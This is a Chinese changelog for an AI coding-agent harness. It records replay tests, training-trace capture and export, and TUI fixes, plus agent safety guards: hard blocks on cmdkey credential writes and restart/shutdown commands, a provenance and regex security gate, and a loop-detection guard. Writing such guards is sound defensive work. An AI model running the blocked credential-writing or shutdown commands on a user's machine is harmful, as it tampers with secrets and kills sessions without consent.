- 新增 `scripts/check-docs.ps1`：只扫 `git ls-files` 的 `*.md`，校验相对链接目标存在；
  跳过 URL/锚点/行内代码/代码块，处理 `%XX` 与 `\`→`/`。
- 历史 `CHANGELOG.md` 的 `cncoder-*` 旧路径冻结进 `scripts/docs-link-baseline.txt`
  （按「文件|目标」匹配，不含行号；只能缩小），新增坏链直接失败。
- CI 新增 `Documentation Links` job。

### 工程：会话级重放快照（keyless）

**来源**：`docs/dsh-gap-analysis-2026-11-23.md` G1 —— DSH 有 369 个录制会话快照场景，
本项目一个都没有，导致「单测绿、产品坏」的回归拦不住。

- 新增 `crates/sinocode-core/src/agent/tests/replay.rs`：用夹具里的脚本化模型响应驱动
  真实 AgentLoop，断言请求次数、消息角色序列、工具结果与模型可见面。
- 新增 5 个夹具（`crates/sinocode-core/tests/fixtures/replay/`）：纯文本、读文件、
  读缺失文件恢复、任务清单更新、Goal Gate 拦截不完整总结。
- 不变量：每次请求以 `system` 开头并带 `user`；工具调用后的下一次请求必须带 `tool` 历史。
- `SINOCODE_SNAPSHOT=update` 刷新断言片段，`SINOCODE_REPLAY_DEBUG=1` 打印实际消息链。
- 边界：不联网、不实现真实模型重录；工具真实执行，夹具使用临时工作目录。
- 已做负向实证：改错一条断言后测试精确报出夹具名/角色/索引/实际内容。

### 优化：图片卸载（image offload），长会话不再被旧图撑爆

**来源**：`docs/dsh-gap-analysis-2026-11-23.md` G11。图片以 base64 内联进请求，
一张 1MB 的 PNG 约占 1.33M 字符；旧图对当前任务价值很低，却每轮重复计入输入。

- 新增 `crates/sinocode-core/src/agent/image_offload.rs`：请求构建时从最新往前保留
  图片，超出张数（默认 4）或字节预算（默认 2MB）后，把整条消息的图片替换为文本占位符。
- **`messages` 永远保留原图**，投影只作用于请求；rewind / 导出 / UI 不受影响。
- 三条请求路径统一走 `AgentLoop::project_for_request`（context_edit + 图片卸载），
  新增接线契约 `image-offload-request-projection`。
- 配置：`AgentLoopConfig.max_inline_images` / `max_inline_image_bytes`。
- 端到端快照 `image_offload_keeps_newest`：真实读取 5 张图，断言每次请求图片张数为
  `[0,1,2,3,4,4]`，证明第 6 次请求确实卸载了最旧一张。
- 边界：尚未实现 content-addressed 附件存储；恢复原图仍需 `read_file` 重新读取。

### 工程：覆盖率门禁（sinocode-sandbox ≥ 80%）

- CI 新增 `Coverage (sandbox)`：WSL/Ubuntu 用 `cargo-llvm-cov` 测得基线 **84.87%**
  （3608 行），先设 80% 门槛，留 4.87pp 余量，后续按 crate 扩围再提高。
- 显式覆盖仓库 `.cargo/config.toml` 的 Windows 默认 target 与 `crt-static`。
- **顺带修复跨平台缺陷**：`permission` 的「反斜杠尾部规范化」用例原来用
  `C:\Users\...` 断言 Windows 路径语义，在 Ubuntu 上必失败；改为 POSIX 路径验证
  尾部分隔符规范化，Windows 语义单独 `#[cfg(windows)]` 门控。

## [1.0.593] — 2026-11-23

### 修复（复杂任务可靠性 P0/P1）：把「改 → 回读 → 抗回滚」变成确定性门禁

**来源**：三份真实失败会话复盘（`docs/agent-reliability-plan-2026-11-22.md` §4/§9）。
核心问题不是模型不知道怎么做，而是 harness 在关键环节给出了错误信号：改了系统值
没有回读就被当成完成、嵌套 shell 被外层展开成 `ParserError`、压缩把最后一句辱骂
写成任务目标、工具输出中段被销毁且不可取回。

- **D13 凭据命令守卫**：`cmdkey /generic|/add` 硬拒；凭据写入类命令检测
  `你的密码` / `your password` / `TODO` 等占位符；`/delete` 前必须同链先 `/list`。
- **E3 重启命令拦截**：`restart-computer` / `stop-computer` 与 `shutdown` 同档硬拒，
  避免模型直接终止当前会话。
- **E1 变更台账 + 回读门禁**：`run_command` 成功且被 `classify_system_mutation`
  认出的 Windows 系统变更进入运行时台账；后续只读回读命中目标/期望值才标记 verified；
  Goal Gate 在启发式之前拦截未回读变更并给出具体命令。
- **D1 嵌套 PowerShell**：Windows PowerShell 家族统一改用 `-EncodedCommand`
  （UTF-16LE + base64），外层不再二次展开脚本里的 `$变量`；同族解包保留，
  跨族执行附语义提示。
- **D2 描述参数容忍**：在校验前剥离 `intent` / `reason` / `thought` 等描述性白名单键，
  只删白名单，拼写错误仍会报缺参。
- **D5 工具输出可恢复**：微压缩覆盖前把原文存入 `tool_result_store` 并保护 id，
  裁剪标记带 `read_tool_result` 指引；最近 2 条与含错误特征的输出不参与微压缩。
- **D6 工具名回填**：压缩摘要与 digest 按 `tool_call_id` 回填真实工具名，
  不再出现「未知工具」。
- **D7 根目标保护**：`is_meta_feedback_message` 过滤情绪/元反馈，`root_goal` 只写首次
  实质任务并随会话持久化；`effective_task_goal` 优先根目标。
- **D8 续行条件化**：压缩后的强制续行改为「有具体未完成证据」才触发，配额 3 → 1。
- **D10 累计计数器**：进度摘要优先用历史回推，GUI 每轮重建引擎后不再显示 0/200。
- **D4 空路径**：`working_dir="."` 时相对路径不再被规范化成空串。
- **D3 新文件编码**：新建 `.ps1` 含非 ASCII 默认 UTF-8+BOM，`.bat/.cmd` 默认 GBK，
  回执标明编码。
- **D12 临时脚本提示**：同一轮第 2 个 `check*/validate*/probe*` 脚本起提示复用/清理。
- **E5 内联回读**：`run_command` 支持 `verify` / `expect`，主命令成功后自动回读比对，
  不匹配即判本次调用失败。
- **E4 持久性审计**：未验证的 registry/bcd 变更提示里附 GPO / UEFI 锁 /
  待生效更新回滚 / 服务重写四项只读检查。
- **E2 todo 验证字段**：`todo_write` 支持 `verify` / `expect`；带 verify 的条目标
  completed 时必须在历史工具结果里找到对应成功证据，否则退回 in_progress 并注入命令。
- **E7 依赖模型提示**：第二次同族失败不再只说「换方法」，要求先列完整依赖层
  （底层前提 → 主开关 → 辅助项 → 反向覆盖源）。
- **D11 路径可见性**：写入 AppData 等不易发现的目录时，回执附实际落点与桌面路径。
- **E6 runbook**：`AgentLoop::render_runbook` 把 E1 台账渲染成 Markdown（变更清单 /
  原始命令 + 回读命令 / 回滚方式 / 持久性检查）；CLI `/runbook` 本地落盘
  `~/.sinocode/sessions/{会话ID}.runbook.md` 并打印绝对路径，不调用模型。
  台账是运行时字段，只覆盖当前进程/当前会话；GUI/TUI 本轮未接入。

**验证**：`cargo test -p sinocode-core` 2500+ 用例通过；`cargo test -p sinocode-cli
--bin sinocode` 通过；`cargo clippy -p sinocode-core -p sinocode-cli --all-targets
-- -D warnings` 零告警；`cargo fmt --all -- --check`；
`pwsh ./scripts/check-wiring.ps1` 97 条契约 0 失败（新增 `runbook-render` /
`runbook-slash`）；`cargo metadata --locked` 与锁文件一致。

### 改进（TT-005~010）：训练数据闭环与安全硬化 —— 二轮复查后的 P0/P1 落地

**来源**：按 `docs/harness-improvement-plan-2026-11-22.md` 的缺口矩阵（G1–G13），对
`huggingface/trl@ba6fb01`、`huggingface/safeagents@dcf38e0`、`huggingface/OpenEnv@1f9a763`
三个仓库做源码级复检后逐项对齐。此前 TT-004 只落了**计数**，训练侧拿不到 token/logprob。

- **TT-005 完整训练轨迹**（`core/harness_intel.rs`、`core/trace.rs`）：
  `TrainingTurn`（`node_id` / `prompt_token_ids` / `completion_token_ids` /
  `per_token_logps` / `loss_mask` / `reward` / `request` / `response` / `metadata`）与
  `TrainingTrace{schema_version=1}` 落地；`build_loss_mask` 强制 prompt 段全 0；
  `validate_training_turn` 四类错误（mask 长度 / mask 非法值 / prompt 段非 0 / logprob 错位）。
  侧车落盘 `<SINOCODE_HOME>/trace/<session>.jsonl`，逐行 flush、进程级 writer 缓存、
  Unix 尽力 0600。**默认关闭**（`SINOCODE_TRACE_FULL=1` 才写），且只有 `is_trainable()`
  的捕获才落盘——缺 token id 或 logprob 错位的样本不进训练集。
- **TT-006 `reward=None` 语义**：未评分**绝不**被 coerce 成 0；导出时写 JSON `null`，
  元信息里单独计数。
- **TT-007 logprob 模式探测**（`models/provider/openai.rs`）：T=1/T=2 两次探测的 top-2
  logprob gap 比值区分 `processed`(≈0.5) 与 `raw`(≈1.0)，结论随 chunk 下发并入捕获；
  `raw` 只可用于评测。`token_id:N` 哨兵逐位置配对，错位时**保留 id、丢弃整段 logprob**
  并记 `token_logprob_pairing_mismatch`。
- **TT-008 评测可评分化**（`evals`）：新增 `Evaluation{score,success}` 转录事件，
  `compute_metrics` 以它为准（无则回退终态）；`EvalMetrics` 增 `score` /
  `tool_calls_by_name` / `tool_failures_by_name` / `tool_latency_ms_by_name` /
  `tool_budget`；`SuiteConfig` 有界并发 + 单例超时 + 连续失败熔断；报告渲染套件级
  「已评分/未评分/平均得分/工具汇总」与用例级工具明细。
- **TT-009 训练轨迹导出**（`evals/export.rs`、CLI `sinocode trace`）：按 `case_id` 关联
  侧车文件，逐条 `validate_training_turn` 后写 `<case>.training_trace.jsonl` +
  `.meta.json`（含 `schema_version`）。**默认脱敏**：密钥扫描 + 邮箱/家目录路径/公网 IP/
  Bearer 正则，替换后做残留二次扫描，仍残留则直接失败不写盘。关闭需
  `SINOCODE_ALLOW_UNREDACTED_EXPORT=1`。新增子命令 `trace export|show|status`。
- **TT-010 安全判定门**（`sandbox/security.rs` + `core/agent/security_gate.rs`）：
  移植 safeagents 三段式判定链——self-protection（改证据日志）→ 无来源 host（承接
  provenance 结论）→ 正则信号分级；`GuardPolicy` 新增到 `SandboxConfig`
  （`security_mode` / `security_block_severity` / `security_journal_dir`）。
  **默认 `log_only`**：只写 `<SINOCODE_HOME>/security/security_journal.jsonl`、不阻断；
  切 `enforce` 才硬拒（不弹审批框，避免模型用弹窗把策略判定转成人工兜底）。
- **接线门禁**：`check-wiring.ps1` 新增 4 条契约（trace 写入/导出/可训练门控/安全判定门），
  防止「实现了但没接线」。

### 改进（TT-011~013）：组采样、任务准入与 adapter 版本 —— P2/P3 续做

- **TT-011 GRPO 组内优势**（`core/harness_intel.rs` + `evals/runner.rs`）：
  `group_advantages` 对齐 TRL `GRPOTrainer` 的 reduce/whiten——均值与样本标准差只算
  已评分样本、`advantage = (r - mean) / (std + 1e-4)`、`None` 保持 `None`。
  三种组整组丢弃：全未评分、只有 1 个已评分、零方差（TRL 会算出全员 0 继续训练，
  这里判定全 0 优势对策略梯度无贡献，直接丢弃并 warn）。
  `SuiteConfig.n_generations`（`SINOCODE_EVAL_N_GENERATIONS`）>1 时每个 case 以
  `<id>#g<i>` 为 session id 跑 n 次（session id 决定侧车文件名，必须唯一），
  跑完归组写 `CaseOutcome.advantage` / `group_id`，导出时进 `metadata.advantage`。
- **TT-012 任务准入与复筛**（`evals/admission.rs`）：静态准入（空 id/prompt、无脚本轮次、
  fixture 路径越界、id 重复）在花 rollout 预算**之前**拒绝，被拒任务以「准入拒绝」
  出现在报告里而不是消失（`SINOCODE_EVAL_ADMISSION=1` 开启，默认关）；
  复筛按组内通过率给区分度（太简单/太难/适中/样本不足），渲染进报告。
- **TT-013 命名 adapter profile**（`config.rs` + `provider/transport.rs` + 两条推理路径）：
  `[[general.adapter_profiles]]` 定义 `{name, version, body}`，provider 用
  `adapter_profile = "<name>"` 引用；`body` 原样合并进请求体（profile 打底、手写
  `extra_body` 覆盖），版本标签 `{name}-v{version}` 经 `ModelProvider::adapter_tag()`
  记进训练样本 `metadata.adapter`。profile 在 provider 构造期解析成不可变快照，
  切换只能重建 provider——不存在半新半旧请求。
- **报告**：套件级增加「已评分/未评分/平均得分/工具调用汇总/任务区分度」，
  用例级增加工具明细（调用/失败/耗时）与得分。
- **接线门禁**：再新增 4 条契约（组优势/准入/复筛/adapter 版本）。

### 改进（TT-014）：评测规模预估

- **`admission::estimate_cost`**：按脚本轮次声明的 `prompt_tokens`/`completion_tokens`
  估算一次套件运行的规模，返回 `CostEstimate{runs, prompt_tokens, completion_tokens}`。
  `generations` 为 0 归一为 1（配置笔误不该算出"免费跑"），接受任意 `&EvalCase`
  迭代器以便先过滤掉被准入拒绝的任务。
- **接线**：`runner::run_suite_with_config` 在起调度器**之前**打一条「评测规模预估」
  日志（case 数 / 世代数 / token 总量），组采样把 token 乘上 `n_generations`
  这件事因此变得可见。新增接线契约 `eval-cost-estimate-wired`。

### 改进（TT-015）：非流式路径的 token 级捕获（A2）

此前非流式回路的捕获恒为 `CaptureLevel::Text`：`ChatResponse` 根本没有 token id
载体，provider 就算从引擎响应里看到 `prompt_token_ids` / `choices[].token_ids` 也
传不上来，训练侧一条样本都拿不到。本轮补齐整条链路：

- **`models::types::ResponseCapture`**（新）+ `ChatResponse.capture`：
  承载 `prompt_token_ids` / `completion_token_ids` / `per_token_logps` / 告警 /
  `logprob_mode`。`#[serde(default)]` 保证存量 provider 响应体（无该字段）照旧解析，
  空捕获不参与序列化，不改动任何既有响应 JSON。
- **`openai.rs` 非流式解析**：改为一律先解析成 `serde_json::Value`，交给与流式
  **完全相同**的 `capture_engine_token_ids`（同一套 `token_id:N` 哨兵逐位置配对、
  错位时保留 id 丢弃整段 logprob、`return_token_ids` 未开时零开销），再取出响应本体。
  流式与非流式不会出现两套抓取口径。
- **`trajectory::settle_token_capture`**：把「计数轨迹 + `SINOCODE_TRACE_FULL=1` 且
  可训练才落训练侧车」的结算逻辑抽成**唯一写入口**。此前主循环与子代理各抄了一遍，
  非流式回退压根没有——三份口径迟早漂移，尤其「不可训练就跳过」这条门控漏一处就
  等于往训练集灌假样本。三条路径现在都走它，`source` 分别为 `main_loop` /
  `subagent` / `fallback_nonstream`。
- **`TokenCapture::absorb_response`**：非流式一次到位并入捕获，档位仍按
  「有 id → Tokens、有 logprob → Full」推导；托管 provider 的空捕获保持 `Text`
  且不可训练（降级不伪造）。
- **接线门禁**：新增 `nstream-capture-parsed` / `nstream-capture-wired` 两条契约；
  `token-capture-write` 改为校验 `settle_token_capture(`（唯一写入口 + 三条路径）。

### 改进（TT-016）：canary 冒烟集与 `sinocode eval canary`

- **`evals::canary`**：canary 的定义是「故意很小、已知必须通过」——3 个确定性用例
  （写文件→读回 / 编辑既有文件 / 纯文本收尾）覆盖工具主链路与无工具退路，零网络
  零 API Key，几百毫秒出结论。用例直接调用构造函数而**不是**按字符串 id 过滤
  `offline_suite`：任务被改名或删掉会直接编译失败，而按 id 过滤只会让 canary
  静默变成空套件还报「通过」（`CanaryReport::is_ok()` 也显式拒绝零用例的"通过"）。
- **`sinocode eval canary`**：真实生产入口。逐条打印 ✓/✗ 与耗时，任一失败即
  非零退出码，可直接当 CI 门禁。失败原因按「运行级错误 → 失败断言 → 兜底」三级
  取值，运行级错误（脚本耗尽、panic）优先——否则只会看到「断言失败」而掩盖真因。
- **接线门禁**：新增 `eval-canary-wired` 契约。

### 改进（TT-017）：安全证据日志的观测消费（P3）

安全判定链此前是**只写不读**：`SecurityJournal::record` 每命中一次就落盘，
却没有任何消费者——审计线索只能靠人拿编辑器翻 JSONL。

- **`agent::observe_journal`**（core 公开只读门面）：`security_gate` 仍保持私有
  （判定链细节不外泄），只再导出查询函数与摘要结构 `JournalSummary`
  （`suspicious` / `flagged` / `blocked` 三档计数 + 最近 N 条明细 `JournalEntry`）。
- **面板不承载敏感原文**：`JournalEntry` 结构里**没有** `arguments` 字段，只给
  工具名与命中的规则 id。证据正文仍去 `security_journal.jsonl`（已脱敏）查——
  面板是给人看趋势的，不是给人看命令正文的。
- **统计口径有上限**：只扫最近 `SUMMARY_SCAN_CAP = 1000` 条。日志 append-only
  无上限，全量扫描会让打开仪表盘变慢；面板要的是近期分布而非精确账本。
- **GUI**：新增 `get_security_summary` 命令 + 仪表盘「安全证据」卡片（三档计数 +
  最近命中规则）。该区块是**可选观测**：取数失败不算仪表盘错误（旧后端没有这条
  命令），计数为 0 时不占版面。
- **接线门禁**：新增 `security-journal-observed` 契约（82 条 0 失败）。

### 修复（TT-018）：`-9999.0` 是占位值，不是概率

官方 OpenAI 文档规定：token 不在 top-20 之内时 `logprob` 返回 `-9999.0`，语义是
「**该位置不可用**」。此前解析层直接 `as_f64()` 收下，于是 `per_token_logps` 里会
出现一个"真实极低概率"：长度与 token 数完全对齐、类型正确、`validate()` 不报错，
`is_trainable()` 放行——训练侧会拿这个假信号做重要性采样。这正是 RFC 006 说的
「格式完美但语义错误」。

- **解析层**（`openai`）：`capture_engine_token_ids` 遇到占位值**跳过该位置**，
  并记 `logprob_unavailable_sentinel` 告警。跳过后 `per_token_logps` 短于 token 数，
  与既有的 `logprob_misalign` 机制叠加，样本自动不可训练。
- **校验层**（`harness_intel::TokenCapture::validate`）：再拦一道取值，覆盖非流式、
  其他 provider 与存量数据——不管哪条路径漏了过滤，占位值都进不了训练集。
- **存量硬拒**（`validate_training_turn`）：本修复之前落盘的侧车文件里可能已经带着
  占位值，且长度完全对齐、光看长度发现不了。导出与评测都经过该函数，因此历史脏样本
  同样被判非法拒绝，不会混进新训练集。
- **不做的**：不用 `NaN` 或 `-inf` 占位对齐。`NaN` 会污染任何下游统计；`-inf` 在
  重要性采样里是合法极端值，两者都比「少一条样本」更危险。
- 单测 +4：解析层丢弃占位值（id 保留）、全占位时只留 id、校验层把对齐但含占位值
  的样本判为不可训练、`validate_training_turn` 拒绝存量脏样本。接线契约
  `logprob-sentinel-blocked`（83 条 0 失败）。

## [1.0.592] — 2026-11-22

### 改进（TT-001~004）：把 harness 变成可观测的一层 —— 借鉴 Hugging Face harness adapters 配方

**来源**：Hugging Face 2026-11-20 博客《harness-adapters-at-scale》及三个一手开源仓库
（`huggingface/trl` 的 `examples/async_grpo_harbor`、`huggingface/safeagents`、
`huggingface/OpenEnv` RFC 006），已克隆分析。严谨发现：新闻转述的效率奖励权重 0.1 / LR 2e-5
与 TRL 源码不符（实际 `W_TOOL_EFFICIENCY=0.3`、默认 LR 1e-6），且 TRL 原式对「零工具调用
恰好猜对」给满分——本实现对此加固，不照抄新闻数字。

- **TT-001 正确性门控效率分**（`core/harness_intel.rs`）：`efficiency = clip(1 - n/15, 0, 1)`，
  只在成功且有成功工具调用时计分。接线 `SessionStats.efficiency` + evals `EvalMetrics.efficiency`
  （`compute_metrics` 从转录纯函数复算，保持 JSONL 重放一致），报告 Markdown 展示。
- **TT-002 拦截可观测**：移植 safeagents host 来源校验——从对话**剔除 assistant 轮**后建
  provenance 语料，模型自己写出的 host 不算来源；工具执行前只读观测（`sandbox.provenance`
  target，默认不阻断），沙箱网络白名单（`allowed_domains`）注入为合法来源。审计从只写不读
  升级为 `AuditLogger::deny_stats()`（检查 N 次/拦截 M 次/拒绝率/风险与操作分布），
  经 `SandboxGuard::query_deny_stats()` 暴露，REPL `/capture` 命令生产消费。
- **TT-003 extra_body 透传**（`config.rs` + `provider/openai.rs`）：`[[general.providers]]
  extra_body = { lora = "...", return_token_ids = true, ... }` 合并进 OpenAI 兼容请求体，
  核心字段不可覆盖，未配置时请求体字节不变。支持挂载 HF harness adapter（vLLM `--enable-lora`）。
- **TT-004 真实 token 捕获**（`models/types.rs` + `provider/openai.rs` + core `trajectory.rs` + CLI）：
  借鉴 OpenEnv RFC 006，从 SSE JSON 直接提取引擎原生 `prompt_token_ids` / `token_ids` /
  `logprobs`，**绝不本地重分词**；分级校验（flag 缺失/长度错位）显式告警。落盘新事件
  `TrajectoryEvent::TokenCapture`；下游消费 = `/capture` 命令读取展示 + `harness.capture`
  结构化日志。普通 provider 无 token id 时零开销、字节不变。

**发布前审查修复（同日，对上文四条的接线核查）**：
1. **TT-004 捕获实际永不触发**：原实现只在「同一 chunk 同时带 usage 与 token id」时落盘，
   而真实 vLLM/SGLang SSE 中 token id 随内容块到达、usage 只在收尾块（choices 为空）。
   改为跨 chunk 累积（`TokenCapture::merge_chunk`：prompt 全量取最新、completion/logprob
   按序追加）、流收尾统一结算落盘，取消/中断时已捕获数据同样保留。
2. **TT-004 子代理路径漏接**：`run_single.rs::infer_stream`（第二条推理路径，含 mid-stream
   retry）补同款累积与落盘；`token-capture-write` 接线契约 minFiles 2→3。
3. **TT-002 审计统计仍无读取方**：`deny_stats()` 原只有 audit 聚合 + guard 暴露两层 API，
   全仓零消费——「只写不读」缺口并未闭上。REPL `/capture` 补生产消费（拒绝率/风险/操作分布），
   `audit-deny-stats` 契约 minFiles 2→3；`/capture` 同步进 `/help` 与补全器。
4. **TT-002 白名单误报**：provenance 观测原写死空白名单，用户配置的 `allowed_domains`
   内合法外联全部被告警。改为从沙箱守卫注入（`evaluate_host_provenance` 判定链可测试）。
5. **TT-001 文档与实现不符**：`with_efficiency` 声称「供 runner 使用」但零调用；runner
   实际用转录终态门控（这是**正确**选择——断言级 success 不可从转录复算，覆写会破坏
   JSONL 重放一致性契约）。修正文档口径：该方法降级为离线分析入口，生产统一走
   `compute_metrics` 终态门控；两种口径不一致时 runner 记 debug 日志而非静默混用。

**验证**：harness_intel 17 单测（含 merge_chunk 跨块累积/部分 logprob 错位告警回归）、
主循环与子代理两条路径的「token id 内容块 + usage 收尾块」落盘实证测试、白名单注入
判定链回归、openai token 捕获与 extra_body 单测、trajectory 往返单测、sandbox deny_stats
单测、evals 效率分与 JSONL 重放一致性测试通过；全量门禁（fmt / check / clippy /
workspace tests / mcp_conformance / check-wiring / metadata / GUI typecheck / vitest /
Playwright）全绿。

### 新增：TUI「回到底部」提示条支持鼠标点击（与 Ctrl+End 同效）

**需求**：对话区右下角脱离跟随时出现的 ` ↓ Ctrl+End:最新 ` 提示条此前只认
键盘；鼠标点上去落进内容选区分支，毫无反应。现点击条身即回到最新输出并
恢复跟随——与按 `ScrollToBottom`（默认 Ctrl+End，可重绑）走**同一个**
`follow_to_bottom`，普通态/编辑态行为一致。

**实现**（命中与可见严格同源，三处接线）：
1. `tui/render.rs`：`render_chat_area` 回报本帧提示条矩形（没画时 None），
   经 `FrameInfo.jump_hint` 传出；`ChatView` 因此退出 `Component` 统一签名
   （与输入框同理——需要回报几何的组件走专用返回值）。补全菜单、会话/模型
   选择器、搜索条、会话树等浮层打开时回报 None：**被盖住就不可点**。
2. `tui.rs`：`App.jump_hint` 存最近一帧矩形（`note_frame` 接线）；新增
   `on_jump_hint` 命中测试。矩形来自渲染回报，键位重绑改变文案宽度、
   窄屏裁剪后命中范围自动跟随，不存在第二套几何计算。
3. `tui.rs::handle_mouse_event`：左键 Down 分支在滚动条之后、输入框/内容
   选区之前判提示条——点条身回底并清掉选区状态；**最右列仍归滚动条拖拽**
   （提示条压在滚动条底行之上，先判滚动条，两套交互不打架）。

**回归**（3 条新增）：
- `clicking_jump_hint_matches_ctrl_end`：真实渲染→FrameInfo 回报→note_frame
  →点击的端到端接线，与 Ctrl+End 的落点逐项相等；回底后矩形归 None、
  同坐标再点不误触发；
- `jump_hint_click_scrolls_to_bottom_like_ctrl_end`：状态机边界——编辑态
  同效、最右列滚动条优先、未展示（None）不拦截；
- `jump_hint_not_clickable_when_covered_by_overlay`：补全菜单盖住提示条时
  不可点。

**验证**（2026-11-22 全量门禁）：`cargo fmt --all -- --check`、
`cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -- -D warnings`
零告警；`cargo test --workspace` **4862 passed / 0 failed / 21 ignored**
（42 个测试目标；上条 4859 + 本条 3 条新回归，逐名核对 ok，滚动条拖拽与
鼠标端到端旧回归不受影响）；`cargo test -p sinocode-tools --test mcp_conformance`
1 passed；`pwsh ./scripts/check-wiring.ps1` 65 条契约 0 失败；
`cargo metadata --locked` 通过；前端 `npm run typecheck` 通过、
`npm run test` 38 文件 488 passed / 1 skipped、`npm run test:e2e` 5 passed。

### 修复：TUI 空态欢迎页像素徽标被逐行居中撕成散块

**现象**：TUI 启动 / `/clear` 后的空态欢迎页，左侧像素机器人各行水平错位、
被撕成散块（实测截图）。v1.0.591 的并排横幅把徽标 span 与右侧三行文案拼进
**同一行**再整体 `Alignment::Center`——ratatui 的 `Paragraph` 按**每行显示宽度**
逐行居中，三行文案宽度不同，每行被平移的量也不同，拼在行首的徽标跟着逐行漂移。
REPL 是等宽文本流、无逐行居中，同款拼行布局在 REPL 正常，问题只在 TUI。

**修复**（`crates/sinocode-cli/src/tui/render.rs::render_welcome_splash`）：
徽标与文案改为**两个物理隔离的 Rect**——徽标画在固定 `WIDTH`(20) 列的左框
（左对齐，每行恰好 20 列，永不失真），文案画在右侧独立框（左对齐，三行起始 x
相同，空行补齐到 8 行、垂直居中对准脸部），两框间留 `GAP`(2) 列；整块
（图标+间隔+最长文案）作为一个单元在对话区居中，引导行单独整行居中。
终端放不下时仍退化为无图标纯文字，不挤压布局。
配套：`pixel_logo::tui_banner`（拼行实现）连同其单测删除，`GAP` 改
`pub(crate)` 供 render 计算框边界；全仓无其他调用点。
回归：`welcome_splash_shows_pixel_logo_beside_brand_text` 新增「全部半块像素
必须落在连续 WIDTH 列内」断言——逐行错位会让像素横向散开、当场断言失败。

**验证**（2026-11-22 全量门禁，与下条守卫修复合并跑）：
`cargo fmt --all -- --check`、`cargo check --workspace --all-targets`、
`cargo clippy --workspace --all-targets -- -D warnings` 零告警；
`cargo test --workspace` 4859 passed / 0 failed / 21 ignored（42 个测试目标，
含本条回归与下条 4 条 core 回归逐名核对通过）；
`cargo test -p sinocode-tools --test mcp_conformance` 1 passed；
`pwsh ./scripts/check-wiring.ps1` 65 条契约 0 失败；`cargo metadata --locked` 通过；
前端 `npm run typecheck` 通过、`npm run test` 38 文件 488 passed / 1 skipped、
`npm run test:e2e` 5 passed（复用本机已装 Playwright Chromium，未新下载）。

### 修复：「无实质进展循环」守卫在后台任务等待期误判 + 模型恢复「切换到自身」无限续命

**现象**（2026-11-22 01:00–01:42 GUI 会话 `session_202611211044095260000` 实证）：
发布脚本 `run_in_background:true` 转后台执行 16 分钟期间，模型按框架回执引导
轮询日志（`Get-Content publish_1.0.591.log -Tail N; tasklist /FI "PID eq 47292"`），
被「识别到模型可能陷入无实质进展循环」连打 **6 次 nudge + 5 次自动切模型**；
这 5 次「切换」全是 `raccoon/sn-qwen4-max-p → magpie/raccoon/sn-qwen4-max-p`——
剥前缀后是**同一个模型**，每次都报「顺序链第 1/3 轮」，停滞计数反复清零，
守卫被无限续命。最终任务在路由推理超时重试耗尽后死亡，发布结果无人收口。

**根因与修复**（三处，均有回归测试钉死）：

1. **GUI 主循环后台看护接线在 Phase B 重构中被误删**
   （`crates/sinocode-core/src/agent/async_tools/impl_finalize.rs`）。
   v1.0.505（commit 3a506150）把串行/并发后处理合并进 `finalize_tool_call` 时，
   删掉了 `maybe_spawn_background_watch` 调用，只剩 CLI 路径
   （`tool_execution.rs`）还在接线。GUI 的 `step_execute` 走共享后处理，
   后台命令从此无人看护：`async_tools` 恒空 → `awaiting_background_work`
   恒 false → v1.0.577 加的「后台任务在飞时豁免轮询」条款在 GUI 完全失效；
   进程结束后结果也不回填。修复：把接线补回共享后处理（占位阶段之前），
   两条主循环口径重新一致。
   回归：`test_finalize_tool_call_registers_background_watch`。

2. **模型恢复接受「切换到自身」的假切换**
   （`crates/sinocode-core/src/agent/construct.rs::try_model_recovery`）。
   magpie 聚合网关目录被污染：`available_models` 同时含
   `raccoon/sn-qwen4-max-p` 与 `magpie/raccoon/sn-qwen4-max-p`。
   `api_model_name` 认领优先把链项归一成带前缀形态，与运行时裸名字符串不等
   → `advance_model_chain` 判「没试过的备选」；实际路由剥前缀后落到同一
   提供商同一模型。假切换被接受后停滞计数清零，每 8 轮空转就「恢复」一次，
   永远走不到链上真正的下一个模型。修复：切换前用**实际路由结果**
   （`resolve_provider_for_model` → (提供商, API 模型名)）做等值判定，
   同路由的链项记入跨轮账本跳过，单调收敛到真正的备选或「无可用模型」。
   回归：`test_model_recovery_skips_self_route_switch_on_polluted_catalog`、
   `test_model_recovery_exhausts_when_only_self_route_variants_remain`。

3. **nudge 文案轮数写死检查点常量**
   （`crates/sinocode-core/src/agent/run_loop.rs`）。
   v1.0.588 修复「nudge 后清空计数」时保留了 `nudge_at`（=阈值一半，恒 4）
   作为文案轮数，计数爬到 5/6/7 轮仍报「连续 4 轮」，低报停滞程度。
   修复：文案与 Warning 事件改用当前 `consecutive_no_content_iterations`。
   回归：`test_progress_check_nudge_rounds_follow_actual_count`。

**识别准确性的边界说明**：01:00–01:08 的 4 次 nudge + 1 次切模型打在
git 状态查询同参连发（最长 9 轮完全同参）的真循环上，识别正确、
升级路径（nudge→切模型）合理；同时段执行器层 Doom Loop 对同参 git 状态查询
的 6 次拦截（01:02:15–01:08:15）也全部命中真循环，两层守卫在该阶段口径一致。
01:08 之后发布等待期的 6 次 nudge + 5 次切模型全部是上述缺陷①②叠加的误判
（该阶段 Doom Loop 层因「输出变化/主动间隔」信号未再拦截，行为正确）。

**验证**：`cargo test --workspace` 全量 4859 passed / 0 failed；新增 4 条回归后
`-p sinocode-core --lib` 复跑 2447 passed、`-p sinocode-tools --test mcp_conformance` 1 passed；
`cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -- -D warnings`、
`cargo fmt --all -- --check`、`pwsh ./scripts/check-wiring.ps1`（65 条契约 0 失败）、
`cargo metadata --locked`、前端 `npm run typecheck`、`npm run test`
（38 文件 488 passed / 1 skipped）与 `npm run test:e2e`（5 passed）全部通过。

## [1.0.591] — 2026-11-21

### 修复：GBK 编码的既有文件让检查点 diff 整份报错（变更面板打不开）

**现象**：GUI「文件变动」列表（`diff_with_current`）与任务完成总结的单文件 diff
（`diff_checkpoint_file_with_current`）读当前磁盘内容都用 `tokio::fs::read_to_string`。
项目里只要有一个 GBK 编码的既有文件被检查点记录，整个 diff 请求直接报
`stream did not contain valid UTF-8`——不是该文件缺一条 diff，而是**整个变更视图打不开**。

**修复**（`crates/sinocode-core/src/checkpoint.rs`）：两条路径统一改为
`tokio::fs::read` + `sinocode_tools::decode_output`（UTF-8 → GBK → Shift_JIS → Big5），
与 `diff_with_session_baseline`、`read_file` 工具同口径。快照侧维持 R13-CKPT-002 语义：
非 UTF-8 文件按十六进制 + `BINARY_CONTENT_PREFIX` 存储，rewind 时逐字节还原，不会误删。

**验证**：
